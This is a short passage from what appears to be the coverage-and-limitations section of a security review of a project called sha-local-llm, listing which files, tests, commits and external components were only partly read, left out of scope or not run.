  for sinks and sends, not read. In sha-local-llm: `llm.py`, `models.py` after line 140, migrations before
  m0023, and parts of `calendar.py`, `drive.py` and `whatsapp.py`. Tests were read for intent only. No test
  suite was run.
- **Git history.** The commit lists of the last days and the current code were read; the diffs were not read
  one by one, apart from the root-side files (identical between release 9 and now).
- **Out of scope by decision:** the APK and the icon zip on the website (not opened), and third-party
  services (Google, GitHub, the push services).
- **External review of SHA-PQ v1** (an accepted risk). This was a comparison of code with the spec, not a
  cryptographic proof.
